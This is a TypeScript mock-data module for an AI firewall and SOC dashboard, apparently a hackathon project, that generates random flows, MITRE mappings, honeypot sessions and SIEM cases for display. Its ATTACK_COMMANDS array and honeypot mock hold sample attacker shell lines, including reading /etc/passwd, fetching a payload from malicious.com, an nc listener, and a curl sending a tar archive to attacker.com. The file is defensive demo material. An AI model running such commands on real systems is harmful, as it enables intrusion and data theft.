// Competition-Grade Mock API for AI-NGFW Dashboard
// SIH 2025 - Advanced Features

import type {
  Flow,
  FlowsResponse,
  FlowTimeline,
  FlowTimelineStage,
  MITREEvidence,
  MITRETacticDetail,
  MITRETechniqueDetail,
  EvidenceItem,
  MITREGraphNode,
  MITREGraphEdge,
  HoneypotSessionDetail,
  CommandEvent,
  NetworkEvent,
  FileArtifact,
  AttackChainNode,
  AttackChainEdge,
  SandboxAnalysis,
  ProcessNode,
  RLFeedbackDetail,
  FLContribution,
  RLPolicy,
  PolicyChange,
  PolicySimulation,
  WazuhAlert,
  TheHiveCase,
  Observable,
  Task,
  CortexJob,
  CortexResponder,
  DemoMode,
  AnalystNote,
  ApiResponse,
} from '@/types';

// ========================================
// UTILITY FUNCTIONS
// ========================================

const randomBetween = (min: number, max: number) => 
  Math.floor(Math.random() * (max - min + 1) + min);

const randomFloat = (min: number, max: number) => 
  Math.random() * (max - min) + min;

const randomChoice = <T>(arr: T[]): T => 
  arr[Math.floor(Math.random() * arr.length)];

const generateIP = () => 
  `${randomBetween(1, 255)}.${randomBetween(0, 255)}.${randomBetween(0, 255)}.${randomBetween(0, 255)}`;

const generateId = (prefix: string) => 
  `${prefix}-${Math.random().toString(36).substr(2, 9)}`;

const generateHash = (type: 'md5' | 'sha1' | 'sha256') => {
  const lengths = { md5: 32, sha1: 40, sha256: 64 };
  return Array.from({ length: lengths[type] }, () => 
    Math.floor(Math.random() * 16).toString(16)
  ).join('');
};

// Mock data constants
const COUNTRIES = ['US', 'CN', 'RU', 'IN', 'BR', 'DE', 'JP', 'GB', 'FR', 'KR'];
const ASN_PROVIDERS = ['AS15169 Google', 'AS8075 Microsoft', 'AS16509 AWS', 'AS13335 Cloudflare', 'AS14061 DigitalOcean'];
const PROTOCOLS = ['TCP', 'UDP', 'ICMP', 'HTTP', 'HTTPS', 'DNS', 'SSH', 'FTP'];
const MITRE_TECHNIQUES = [
  'T1595', 'T1190', 'T1133', 'T1078', 'T1566', 'T1059', 'T1053', 'T1021',
  'T1098', 'T1003', 'T1071', 'T1041', 'T1048', 'T1567', 'T1486', 'T1490'
];
const MITRE_TACTICS = [
  { id: 'TA0001', name: 'Initial Access', color: '#ff6b6b' },
  { id: 'TA0002', name: 'Execution', color: '#ff9f40' },
  { id: 'TA0003', name: 'Persistence', color: '#ffd93d' },
  { id: 'TA0004', name: 'Privilege Escalation', color: '#a0e7e5' },
  { id: 'TA0005', name: 'Defense Evasion', color: '#b4a7d6' },
  { id: 'TA0006', name: 'Credential Access', color: '#ff5e78' },
  { id: 'TA0007', name: 'Discovery', color: '#6bcf7f' },
  { id: 'TA0008', name: 'Lateral Movement', color: '#f8b500' },
  { id: 'TA0009', name: 'Collection', color: '#a8dadc' },
  { id: 'TA0010', name: 'Exfiltration', color: '#e63946' },
  { id: 'TA0011', name: 'Command and Control', color: '#457b9d' },
  { id: 'TA0040', name: 'Impact', color: '#d62828' }
];

const ATTACK_COMMANDS = [
  'whoami', 'uname -a', 'cat /etc/passwd', 'wget http://malicious.com/payload',
  'chmod +x exploit.sh', './exploit.sh', 'nc -lvp 4444', 'python -c "import pty;pty.spawn(\'/bin/bash\')"',
  'find / -name "*.key"', 'tar -czf data.tar.gz /home', 'curl attacker.com/exfil -d @data.tar.gz'
];

// ========================================
// FLOW TABLE API
// ========================================

let flowsCache: Flow[] = [];

const generateFlow = (id: number): Flow => {
  const labels = ['benign', 'suspicious', 'malicious', 'unknown'];
  const label = randomChoice(labels);
  const isMalicious = label === 'malicious' || label === 'suspicious';
  const captureToHoneypot = isMalicious && Math.random() > 0.7;
  
  const tier1Score = label === 'malicious' ? randomFloat(0.8, 0.99) :
                     label === 'suspicious' ? randomFloat(0.5, 0.8) :
                     randomFloat(0.0, 0.5);
  
  const tier2Confidence = label === 'malicious' ? randomFloat(0.85, 0.99) :
                          label === 'suspicious' ? randomFloat(0.6, 0.85) :
                          randomFloat(0.3, 0.7);
  
  const mitreTechniques = isMalicious ? 
    Array.from({ length: randomBetween(1, 4) }, () => randomChoice(MITRE_TECHNIQUES)) : [];
  
  const rlAction = isMalicious ? 
    (captureToHoneypot ? 'redirect' : randomChoice(['block', 'quarantine'])) :
    randomChoice(['allow', 'allow', 'allow', 'quarantine']);
  
  const peoDecision = Math.random() > 0.9 ? 'modified' : 
                      Math.random() > 0.95 ? 'rejected' : 'approved';
  
  return {
    flowId: `f-${String(id).padStart(6, '0')}`,
    timestamp: new Date(Date.now() - randomBetween(0, 3600000)).toISOString(),
    srcIp: generateIP(),
    srcAsn: randomChoice(ASN_PROVIDERS),
    srcGeo: randomChoice(COUNTRIES),
    dstIp: generateIP(),
    dstHostname: `server-${randomBetween(1, 99)}.example.com`,
    protocol: randomChoice(PROTOCOLS),
    srcPort: randomBetween(1024, 65535),
    dstPort: randomChoice([80, 443, 22, 3389, 8080, 3306]),
    bytes: randomBetween(512, 1048576),
    packets: randomBetween(10, 1000),
    tier1: {
      score: tier1Score,
      anomalyConfidence: tier1Score,
      features: {
        packetRate: randomFloat(0, 1),
        byteEntropy: randomFloat(0, 1),
        portScan: randomFloat(0, 1),
        ja3Hash: randomFloat(0, 1),
        dnsEntropy: randomFloat(0, 1),
      },
      shapValues: {
        packetRate: randomFloat(-0.3, 0.3),
        byteEntropy: randomFloat(-0.3, 0.3),
        portScan: randomFloat(-0.3, 0.3),
        ja3Hash: randomFloat(-0.3, 0.3),
        dnsEntropy: randomFloat(-0.3, 0.3),
      },
      sparkline: Array.from({ length: 20 }, () => randomFloat(0, 1)),
    },
    tier2: {
      label,
      confidence: tier2Confidence,
      mitreTechniques,
      topFeatures: [
        { name: 'payload_entropy', value: randomFloat(0, 1), contribution: randomFloat(0.1, 0.4) },
        { name: 'tcp_flags_anomaly', value: randomFloat(0, 1), contribution: randomFloat(0.1, 0.3) },
        { name: 'dns_query_length', value: randomFloat(0, 1), contribution: randomFloat(0.05, 0.25) },
      ],
      shapExplanation: {
        payload_entropy: randomFloat(-0.5, 0.5),
        tcp_flags_anomaly: randomFloat(-0.5, 0.5),
        dns_query_length: randomFloat(-0.5, 0.5),
      },
    },
    rl: {
      action: rlAction as any,
      confidence: randomFloat(0.7, 0.99),
      actionDistribution: [
        { action: 'allow', probability: rlAction === 'allow' ? randomFloat(0.7, 0.9) : randomFloat(0.1, 0.3) },
        { action: 'block', probability: rlAction === 'block' ? randomFloat(0.7, 0.9) : randomFloat(0.1, 0.3) },
        { action: 'redirect', probability: rlAction === 'redirect' ? randomFloat(0.7, 0.9) : randomFloat(0.05, 0.2) },
        { action: 'quarantine', probability: rlAction === 'quarantine' ? randomFloat(0.6, 0.8) : randomFloat(0.1, 0.25) },
      ],
      reason: `High ${label} confidence with MITRE: ${mitreTechniques.join(', ') || 'none'}`,
      stateVector: {
        tier1Score,
        tier2Confidence,
        mitreCount: mitreTechniques.length,
        entropy: randomFloat(0, 1),
        ja3Score: randomFloat(0, 1),
      },
    },
    peo: {
      decision: peoDecision as any,
      reason: peoDecision === 'approved' ? 'Automated approval - high confidence' :
              peoDecision === 'modified' ? 'Modified to quarantine instead of block' :
              'Rejected - false positive pattern detected',
      appliedAction: peoDecision === 'approved' ? rlAction : 
                     peoDecision === 'modified' ? 'quarantine' : 'allow',
      timestamp: new Date(Date.now() - randomBetween(0, 60000)).toISOString(),
      approvedBy: peoDecision === 'modified' ? 'RL-Engine-v2' : undefined,
    },
    cortex: {
      status: captureToHoneypot || rlAction === 'block' ? 
              randomChoice(['completed', 'executing', 'completed', 'completed']) as any :
              'pending' as any,
      responderId: captureToHoneypot || rlAction === 'block' ? generateId('resp') : undefined,
      responderName: captureToHoneypot ? 'HoneypotRedirect_1.0' :
                     rlAction === 'block' ? 'FirewallBlock_2.1' :
                     undefined,
      executionId: captureToHoneypot || rlAction === 'block' ? generateId('exec') : undefined,
      startTime: captureToHoneypot || rlAction === 'block' ? 
                 new Date(Date.now() - randomBetween(0, 30000)).toISOString() : undefined,
      completionTime: captureToHoneypot || rlAction === 'block' ?
                      new Date(Date.now() - randomBetween(0, 10000)).toISOString() : undefined,
      logs: captureToHoneypot || rlAction === 'block' ? [
        'Responder initiated',
        'Policy check passed',
        'Action executed successfully',
      ] : [],
    },
    honeypot: {
      captured: captureToHoneypot,
      sessionId: captureToHoneypot ? generateId('hp') : undefined,
      redirectTime: captureToHoneypot ? new Date(Date.now() - randomBetween(0, 20000)).toISOString() : undefined,
      interactionCount: captureToHoneypot ? randomBetween(5, 50) : undefined,
    },
    wazuhAlertId: isMalicious && Math.random() > 0.5 ? generateId('wz') : undefined,
    theHiveCaseId: isMalicious && Math.random() > 0.7 ? generateId('TH') : undefined,
    tags: isMalicious ? ['malicious', randomChoice(['apt', 'ransomware', 'botnet', 'exploit'])] :
          label === 'suspicious' ? ['suspicious', 'investigation'] :
          ['benign'],
    notes: Math.random() > 0.9 ? 'Flagged for manual review by analyst' : undefined,
  };
};

export const getFlows = (page = 1, size = 50, filter?: any): FlowsResponse => {
  if (flowsCache.length === 0) {
    flowsCache = Array.from({ length: 200 }, (_, i) => generateFlow(i + 1));
  }
  
  const start = (page - 1) * size;
  const end = start + size;
  
  return {
    data: flowsCache.slice(start, end),
    meta: {
      total: flowsCache.length,
      page,
      size,
      totalPages: Math.ceil(flowsCache.length / size),
    },
  };
};

export const getFlowById = (flowId: string): Flow | undefined => {
  if (flowsCache.length === 0) {
    flowsCache = Array.from({ length: 200 }, (_, i) => generateFlow(i + 1));
  }
  return flowsCache.find(f => f.flowId === flowId);
};

// ========================================
// FLOW TIMELINE API
// ========================================

export const getFlowTimeline = (flowId: string): FlowTimeline => {
  const flow = getFlowById(flowId);
  if (!flow) {
    return {
      flowId,
      stages: [],
      replayState: 'stopped',
      currentStage: 0,
    };
  }
  
  const stages: FlowTimelineStage[] = [
    {
      id: '1-capture',
      name: 'capture',
      label: 'DPDK Capture',
      timestamp: flow.timestamp,
      status: 'completed',
      data: {
        srcIp: flow.srcIp,
        dstIp: flow.dstIp,
        protocol: flow.protocol,
        bytes: flow.bytes,
        packets: flow.packets,
      },
      explanation: 'Packet captured via DPDK zero-copy ingestion pipeline',
    },
    {
      id: '2-tier1',
      name: 'tier1',
      label: 'Tier-1 (Isolation Forest)',
      timestamp: new Date(new Date(flow.timestamp).getTime() + 50).toISOString(),
      status: 'completed',
      data: flow.tier1,
      explanation: `Anomaly score: ${flow.tier1.score.toFixed(3)}. Features analyzed: packet rate, entropy, port patterns.`,
      expandedDetails: {
        shapSummary: flow.tier1.shapValues,
        topFeatures: Object.entries(flow.tier1.features || {})
          .sort(([, a], [, b]) => (b as number) - (a as number))
          .slice(0, 3),
      },
    },
    {
      id: '3-tier2',
      name: 'tier2',
      label: 'Tier-2 (XGBoost)',
      timestamp: new Date(new Date(flow.timestamp).getTime() + 150).toISOString(),
      status: 'completed',
      data: flow.tier2,
      explanation: `Classification: ${flow.tier2.label} (${(flow.tier2.confidence * 100).toFixed(1)}% confidence)`,
      expandedDetails: {
        topFeatures: flow.tier2.topFeatures,
        shapExplanation: flow.tier2.shapExplanation,
      },
      links: flow.tier2.mitreTechniques.length > 0 ? [
        { label: 'View MITRE Mapping', url: `/dashboard/mitre/${flowId}` },
      ] : [],
    },
  ];
  
  if (flow.tier2.mitreTechniques.length > 0) {
    stages.push({
      id: '4-mitre',
      name: 'mitre',
      label: 'MITRE ATT&CK Mapping',
      timestamp: new Date(new Date(flow.timestamp).getTime() + 200).toISOString(),
      status: 'completed',
      data: {
        techniques: flow.tier2.mitreTechniques,
        count: flow.tier2.mitreTechniques.length,
      },
      explanation: `Mapped to ${flow.tier2.mitreTechniques.length} MITRE technique(s)`,
      links: [
        { label: 'Deep Dive', url: `/dashboard/mitre/${flowId}` },
      ],
    });
  }
  
  stages.push({
    id: '5-rl',
    name: 'rl',
    label: 'RL Decision',
    timestamp: new Date(new Date(flow.timestamp).getTime() + 300).toISOString(),
    status: 'completed',
    data: flow.rl,
    explanation: `Proposed action: ${flow.rl.action.toUpperCase()} (${(flow.rl.confidence * 100).toFixed(1)}% confidence)`,
    expandedDetails: {
      actionDistribution: flow.rl.actionDistribution,
      stateVector: flow.rl.stateVector,
    },
  });
  
  stages.push({
    id: '6-peo',
    name: 'peo',
    label: 'PEO Review',
    timestamp: flow.peo.timestamp,
    status: 'completed',
    data: flow.peo,
    explanation: `Decision: ${flow.peo.decision.toUpperCase()} - ${flow.peo.reason}`,
  });
  
  if (flow.cortex.status !== 'pending') {
    stages.push({
      id: '7-cortex',
      name: 'cortex',
      label: 'Cortex Execution',
      timestamp: flow.cortex.startTime || new Date(Date.now() - 10000).toISOString(),
      status: flow.cortex.status === 'completed' ? 'completed' : 'in_progress',
      data: flow.cortex,
      explanation: `Responder: ${flow.cortex.responderName || 'N/A'} - Status: ${flow.cortex.status}`,
      expandedDetails: {
        logs: flow.cortex.logs,
      },
    });
  }
  
  if (flow.honeypot.captured) {
    stages.push({
      id: '8-honeypot',
      name: 'honeypot',
      label: 'Honeypot Capture',
      timestamp: flow.honeypot.redirectTime || new Date(Date.now() - 5000).toISOString(),
      status: 'completed',
      data: flow.honeypot,
      explanation: `Session captured: ${flow.honeypot.sessionId} (${flow.honeypot.interactionCount} interactions)`,
      links: [
        { label: 'View Session', url: `/dashboard/honeypot/${flow.honeypot.sessionId}` },
      ],
    });
    
    stages.push({
      id: '9-feedback',
      name: 'feedback',
      label: 'RL Feedback',
      timestamp: new Date(Date.now() - 2000).toISOString(),
      status: 'completed',
      data: {
        reward: randomFloat(0.3, 0.9),
        labeledSamples: randomBetween(1, 5),
      },
      explanation: 'Honeypot data fed back to RL engine for reward calculation',
    });
    
    stages.push({
      id: '10-fl',
      name: 'fl',
      label: 'FL Contribution',
      timestamp: new Date(Date.now() - 1000).toISOString(),
      status: 'completed',
      data: {
        round: randomBetween(100, 500),
        samples: randomBetween(1, 10),
      },
      explanation: 'Labeled samples contributed to Federated Learning round',
    });
  }
  
  return {
    flowId,
    stages,
    replayState: 'stopped',
    currentStage: 0,
  };
};

// ========================================
// MITRE EVIDENCE API
// ========================================

export const getMITREEvidence = (flowId: string): MITREEvidence => {
  const flow = getFlowById(flowId);
  if (!flow || flow.tier2.mitreTechniques.length === 0) {
    return {
      flowId,
      tactics: [],
      techniques: [],
      evidence: [],
      graphData: { nodes: [], edges: [] },
    };
  }
  
  const tacticMap = new Map<string, MITRETacticDetail>();
  const techniques: MITRETechniqueDetail[] = [];
  const evidence: EvidenceItem[] = [];
  const graphNodes: MITREGraphNode[] = [];
  const graphEdges: MITREGraphEdge[] = [];
  
  flow.tier2.mitreTechniques.forEach((techId) => {
    const tactic = randomChoice(MITRE_TACTICS);
    
    if (!tacticMap.has(tactic.id)) {
      tacticMap.set(tactic.id, {
        id: tactic.id,
        name: tactic.name,
        description: `${tactic.name} techniques detected in this flow`,
        matchedTechniques: [],
        color: tactic.color,
      });
      graphNodes.push({
        id: tactic.id,
        label: tactic.name,
        type: 'tactic',
        matched: true,
      });
    }
    
    tacticMap.get(tactic.id)!.matchedTechniques.push(techId);
    
    const techniqueDetail: MITRETechniqueDetail = {
      id: techId,
      name: `Technique ${techId}`,
      tacticId: tactic.id,
      description: `MITRE ATT&CK technique ${techId} - Advanced threat pattern`,
      confidence: randomFloat(0.7, 0.99),
      matched: true,
      evidence: [
        `Feature: payload_entropy = ${randomFloat(0.8, 1.0).toFixed(3)}`,
        `Pattern match in packet payload`,
        `Behavioral signature detected`,
      ],
      mitigations: [
        'Network segmentation',
        'Application whitelisting',
        'Enhanced monitoring',
      ],
      relatedCases: Math.random() > 0.5 ? [generateId('TH')] : [],
      relatedWazuhAlerts: Math.random() > 0.6 ? [generateId('wz')] : [],
    };
    
    techniques.push(techniqueDetail);
    
    graphNodes.push({
      id: techId,
      label: techniqueDetail.name,
      type: 'technique',
      matched: true,
      confidence: techniqueDetail.confidence,
    });
    
    graphEdges.push({
      source: tactic.id,
      target: techId,
    });
    
    evidence.push({
      feature: 'payload_entropy',
      value: randomFloat(0.8, 1.0),
      techniqueId: techId,
      confidence: randomFloat(0.75, 0.95),
      reason: 'High entropy payload suggests encryption or obfuscation',
    });
  });
  
  return {
    flowId,
    tactics: Array.from(tacticMap.values()),
    techniques,
    evidence,
    graphData: { nodes: graphNodes, edges: graphEdges },
  };
};

// ========================================
// HONEYPOT SESSION API
// ========================================

export const getHoneypotSession = (sessionId: string): HoneypotSessionDetail => {
  const startTime = Date.now() - randomBetween(60000, 3600000);
  const duration = randomBetween(30, 600);
  
  const commandTimeline: CommandEvent[] = ATTACK_COMMANDS.slice(0, randomBetween(5, ATTACK_COMMANDS.length))
    .map((cmd, idx) => ({
      timestamp: new Date(startTime + idx * (duration * 1000 / ATTACK_COMMANDS.length)).toISOString(),
      command: cmd,
      exitCode: Math.random() > 0.8 ? 1 : 0,
      output: Math.random() > 0.5 ? `Output: ${cmd} executed successfully` : undefined,
      risk: cmd.includes('wget') || cmd.includes('exploit') ? 'critical' :
            cmd.includes('passwd') || cmd.includes('nc') ? 'high' :
            cmd.includes('find') ? 'medium' : 'low',
    }));
  
  const networkEvents: NetworkEvent[] = [
    {
      timestamp: new Date(startTime + 10000).toISOString(),
      type: 'dns',
      destination: 'malicious.com',
      data: { query: 'A', response: '198.51.100.50' },
    },
    {
      timestamp: new Date(startTime + 15000).toISOString(),
      type: 'http',
      destination: 'http://malicious.com/payload',
      data: { method: 'GET', status: 200, size: 4096 },
    },
  ];
  
  const fileArtifacts: FileArtifact[] = [
    {
      filename: 'exploit.sh',
      path: '/tmp/exploit.sh',
      size: 2048,
      hash: {
        md5: generateHash('md5'),
        sha1: generateHash('sha1'),
        sha256: generateHash('sha256'),
      },
      timestamp: new Date(startTime + 20000).toISOString(),
      downloadUrl: `/api/honeypot/artifacts/${sessionId}/exploit.sh`,
    },
  ];
  
  const attackChainNodes: AttackChainNode[] = [
    { id: 'n1', type: 'recon', label: 'Initial Recon', timestamp: new Date(startTime).toISOString(), evidence: 'whoami, uname -a' },
    { id: 'n2', type: 'exploit', label: 'Exploit Delivery', timestamp: new Date(startTime + 15000).toISOString(), evidence: 'wget malicious payload' },
    { id: 'n3', type: 'payload', label: 'Payload Execution', timestamp: new Date(startTime + 25000).toISOString(), evidence: './exploit.sh executed' },
    { id: 'n4', type: 'beacon', label: 'C2 Beacon', timestamp: new Date(startTime + 30000).toISOString(), evidence: 'nc connection established' },
  ];
  
  const attackChainEdges: AttackChainEdge[] = [
    { source: 'n1', target: 'n2', action: 'download' },
    { source: 'n2', target: 'n3', action: 'execute' },
    { source: 'n3', target: 'n4', action: 'connect' },
  ];
  
  const sandboxAnalysis: SandboxAnalysis = {
    staticAnalysis: {
      hashes: {
        md5: generateHash('md5'),
        sha1: generateHash('sha1'),
        sha256: generateHash('sha256'),
      },
      strings: ['malicious.com', '/bin/bash', 'eval', 'exec'],
      imports: ['socket', 'subprocess', 'base64'],
      exports: [],
      sections: ['.text', '.data', '.bss'],
    },
    dynamicAnalysis: {
      processTree: [
        {
          pid: 1234,
          name: 'bash',
          cmdline: '/bin/bash exploit.sh',
          children: [
            { pid: 1235, name: 'nc', cmdline: 'nc -lvp 4444', children: [] },
          ],
        },
      ],
      networkIocs: [
        { ip: '198.51.100.50', domain: 'malicious.com', url: 'http://malicious.com/payload' },
      ],
      fileIocs: ['/tmp/exploit.sh', '/tmp/.hidden'],
      registryIocs: [],
    },
    virusTotalResult: {
      detectionRate: '45/70',
      malicious: 45,
      total: 70,
      link: 'https://virustotal.com/gui/file/...',
    },
  };
  
  const rlFeedback: RLFeedbackDetail = {
    labeledSamples: randomBetween(1, 10),
    rewardVector: {
      detection: randomFloat(0.7, 1.0),
      falseNeg: 0,
      honeypot: randomFloat(0.5, 0.9),
    },
    totalReward: randomFloat(0.6, 0.95),
    trainingDataAdded: randomBetween(5, 20),
    timestamp: new Date(startTime + duration * 1000 + 5000).toISOString(),
  };
  
  const flContribution: FLContribution = {
    contributedToRound: true,
    roundId: randomBetween(100, 500),
    samplesContributed: randomBetween(5, 15),
    deltaPublished: true,
    timestamp: new Date(startTime + duration * 1000 + 10000).toISOString(),
  };
  
  return {
    id: sessionId,
    attackerIp: generateIP(),
    attackerAsn: randomChoice(ASN_PROVIDERS),
    attackerGeo: randomChoice(COUNTRIES),
    firstSeen: new Date(startTime).toISOString(),
    lastSeen: new Date(startTime + duration * 1000).toISOString(),
    duration,
    severity: 'high',
    severityScore: randomFloat(0.7, 0.95),
    commandTimeline,
    networkEvents,
    fileArtifacts,
    syscalls: [],
    attackChain: { nodes: attackChainNodes, edges: attackChainEdges },
    sandboxAnalysis,
    rlFeedback,
    flContribution,
  };
};

// ========================================
// RL POLICY API
// ========================================

let policiesCache: RLPolicy[] = [];

const generatePolicies = (): RLPolicy[] => {
  const policies: RLPolicy[] = [];
  const now = Date.now();
  
  for (let i = 0; i < 20; i++) {
    const timestamp = new Date(now - (19 - i) * 3600000).toISOString();
    policies.push({
      id: `policy-${i + 1}`,
      version: `v1.${i}`,
      timestamp,
      description: `Policy update based on ${randomBetween(10, 100)} flows`,
      triggeredBy: Math.random() > 0.5 ? generateId('f') : undefined,
      flowId: Math.random() > 0.5 ? generateId('f') : undefined,
      features: ['entropy', 'tcp_flags', 'payload_size', 'port_scan'],
      rewardSignal: randomFloat(-0.2, 0.8),
      policyYaml: `rules:\n  - condition: entropy > 0.8\n    action: block\n    confidence: 0.9`,
      ttl: randomBetween(3600, 86400),
      rollbackRules: ['false_positive_rate > 0.1', 'manual_override'],
      humanApprovalRequired: Math.random() > 0.7,
      approvalStatus: randomChoice(['approved', 'approved', 'pending']),
      approvedBy: Math.random() > 0.5 ? 'analyst-01' : undefined,
      stabilityScore: randomFloat(0.5, 1.0),
    });
  }
  
  return policies;
};

export const getRLPolicies = (): RLPolicy[] => {
  if (policiesCache.length === 0) {
    policiesCache = generatePolicies();
  }
  return policiesCache;
};

export const getPolicyChange = (policyId: string): PolicyChange => {
  const policy = policiesCache.find(p => p.id === policyId);
  if (!policy) {
    throw new Error('Policy not found');
  }
  
  return {
    policyId,
    timestamp: policy.timestamp,
    before: `rules:\n  - condition: entropy > 0.7\n    action: quarantine\n    confidence: 0.85`,
    after: policy.policyYaml,
    reason: policy.description,
    flowId: policy.flowId,
    features: policy.features,
    rewardSignal: policy.rewardSignal,
    shapExplanation: {
      entropy: randomFloat(0.3, 0.7),
      tcp_flags: randomFloat(-0.2, 0.4),
      payload_size: randomFloat(-0.1, 0.3),
    },
    reinforcingFlows: Array.from({ length: 5 }, () => generateId('f')),
  };
};

export const simulatePolicy = (flow: Partial<Flow>): PolicySimulation => {
  return {
    flow,
    currentPolicyAction: randomChoice(['allow', 'block', 'quarantine']),
    confidence: randomFloat(0.7, 0.95),
    explanation: 'Based on current policy rules, this flow would be quarantined due to high entropy',
  };
};

// ========================================
// WAZUH INTEGRATION API
// ========================================

export const getWazuhAlerts = (since?: string): WazuhAlert[] => {
  const alerts: WazuhAlert[] = [];
  const now = Date.now();
  
  for (let i = 0; i < 20; i++) {
    alerts.push({
      id: generateId('wz'),
      timestamp: new Date(now - i * 300000).toISOString(),
      rule: {
        id: String(randomBetween(1000, 9999)),
        level: randomBetween(3, 15),
        description: randomChoice([
          'Possible SSH brute force attack',
          'Multiple authentication failures',
          'Suspicious command execution',
          'Port scan detected',
          'Malware detected',
        ]),
        groups: ['authentication', 'syslog', 'sshd'],
        mitre: Math.random() > 0.5 ? [randomChoice(MITRE_TECHNIQUES)] : [],
      },
      agent: {
        id: `agent-${randomBetween(1, 10)}`,
        name: `server-${randomBetween(1, 20)}`,
        ip: generateIP(),
      },
      data: {
        srcip: generateIP(),
        user: randomChoice(['root', 'admin', 'user']),
        protocol: randomChoice(PROTOCOLS),
      },
      fullLog: `Full log data would be here...`,
      correlationId: generateId('corr'),
      flowId: Math.random() > 0.6 ? generateId('f') : undefined,
    });
  }
  
  return alerts;
};

export const getWazuhAlert = (alertId: string): WazuhAlert | undefined => {
  return getWazuhAlerts().find(a => a.id === alertId);
};

// ========================================
// THEHIVE INTEGRATION API
// ========================================

let casesCache: TheHiveCase[] = [];

export const getTheHiveCases = (): TheHiveCase[] => {
  if (casesCache.length === 0) {
    const now = Date.now();
    casesCache = Array.from({ length: 15 }, (_, i) => ({
      id: generateId('TH'),
      caseId: 1000 + i,
      title: randomChoice([
        'Suspicious network activity investigation',
        'Malware infection analysis',
        'SSH brute force attack',
        'Data exfiltration attempt',
      ]),
      description: 'Automated case created from AI-NGFW flow analysis',
      severity: randomChoice([1, 2, 3, 4]) as 1 | 2 | 3 | 4,
      tlp: randomChoice([0, 1, 2]) as 0 | 1 | 2,
      status: randomChoice(['Open', 'InProgress', 'Resolved']),
      tags: ['ai-ngfw', 'automated', randomChoice(['malware', 'bruteforce', 'exfiltration'])],
      observables: [
        { dataType: 'ip', data: generateIP(), tlp: 2, ioc: true, tags: ['malicious'] },
        { dataType: 'domain', data: 'malicious.com', tlp: 2, ioc: true, tags: ['c2'] },
      ],
      artifacts: [
        { dataType: 'file', data: 'exploit.sh', message: 'Captured from honeypot' },
      ],
      tasks: [
        { id: generateId('task'), title: 'Analyze traffic patterns', status: 'Completed', assignee: 'analyst-01' },
        { id: generateId('task'), title: 'Block malicious IPs', status: 'InProgress', assignee: 'analyst-02' },
      ],
      createdBy: 'ai-ngfw-system',
      createdAt: new Date(now - i * 7200000).toISOString(),
      updatedAt: new Date(now - i * 3600000).toISOString(),
      flowIds: [generateId('f')],
      wazuhAlertIds: Math.random() > 0.5 ? [generateId('wz')] : [],
    }));
  }
  
  return casesCache;
};

export const getTheHiveCase = (caseId: string): TheHiveCase | undefined => {
  return getTheHiveCases().find(c => c.id === caseId);
};

export const createTheHiveCase = (data: Partial<TheHiveCase>): ApiResponse<TheHiveCase> => {
  const newCase: TheHiveCase = {
    id: generateId('TH'),
    caseId: 1000 + casesCache.length,
    title: data.title || 'Untitled case',
    description: data.description || '',
    severity: data.severity || 2,
    tlp: data.tlp || 2,
    status: 'Open',
    tags: data.tags || [],
    observables: data.observables || [],
    artifacts: data.artifacts || [],
    tasks: [],
    createdBy: 'ai-ngfw-system',
    createdAt: new Date().toISOString(),
    updatedAt: new Date().toISOString(),
    flowIds: data.flowIds || [],
    wazuhAlertIds: data.wazuhAlertIds || [],
  };
  
  casesCache.push(newCase);
  
  return {
    success: true,
    data: newCase,
    message: 'Case created successfully',
  };
};

// ========================================
// CORTEX INTEGRATION API
// ========================================

let cortexJobsCache: CortexJob[] = [];

export const getCortexResponders = (): CortexResponder[] => {
  return [
    {
      id: 'resp-001',
      name: 'FirewallBlock_2.1',
      description: 'Block IP address on firewall',
      dataTypeList: ['ip'],
      version: '2.1.0',
    },
    {
      id: 'resp-002',
      name: 'HoneypotRedirect_1.0',
      description: 'Redirect traffic to honeypot',
      dataTypeList: ['ip', 'flow'],
      version: '1.0.0',
    },
    {
      id: 'resp-003',
      name: 'QuarantineHost_1.5',
      description: 'Quarantine host on network',
      dataTypeList: ['ip', 'hostname'],
      version: '1.5.0',
    },
  ];
};

export const triggerCortexResponder = (
  responderId: string,
  observable: any,
  params?: any
): ApiResponse<CortexJob> => {
  const responder = getCortexResponders().find(r => r.id === responderId);
  if (!responder) {
    return {
      success: false,
      error: 'Responder not found',
    };
  }
  
  const job: CortexJob = {
    id: generateId('exec'),
    responderId,
    responderName: responder.name,
    status: 'InProgress',
    startDate: new Date().toISOString(),
    operations: ['Validating input', 'Executing action', 'Logging result'],
  };
  
  cortexJobsCache.push(job);
  
  // Simulate completion after delay
  setTimeout(() => {
    job.status = 'Success';
    job.endDate = new Date().toISOString();
    job.report = { message: 'Action executed successfully', observable };
  }, 2000);
  
  return {
    success: true,
    data: job,
    message: 'Responder triggered successfully',
  };
};

export const getCortexJob = (jobId: string): CortexJob | undefined => {
  return cortexJobsCache.find(j => j.id === jobId);
};

// ========================================
// DEMO MODE & SETTINGS
// ========================================

let demoModeSettings: DemoMode = {
  enabled: true,
  safeWhitelist: ['192.168.1.0/24', '10.0.0.0/8'],
  mockEnforcement: true,
};

export const getDemoMode = (): DemoMode => demoModeSettings;

export const setDemoMode = (settings: Partial<DemoMode>): ApiResponse<DemoMode> => {
  demoModeSettings = { ...demoModeSettings, ...settings };
  return {
    success: true,
    data: demoModeSettings,
    message: 'Demo mode settings updated',
  };
};

// ========================================
// ANALYST NOTES API
// ========================================

let notesCache: AnalystNote[] = [];

export const getAnalystNotes = (flowId: string): AnalystNote[] => {
  return notesCache.filter(n => n.flowId === flowId);
};

export const addAnalystNote = (note: Omit<AnalystNote, 'id' | 'timestamp'>): ApiResponse<AnalystNote> => {
  const newNote: AnalystNote = {
    id: generateId('note'),
    timestamp: new Date().toISOString(),
    ...note,
  };
  
  notesCache.push(newNote);
  
  return {
    success: true,
    data: newNote,
    message: 'Note added successfully',
  };
};
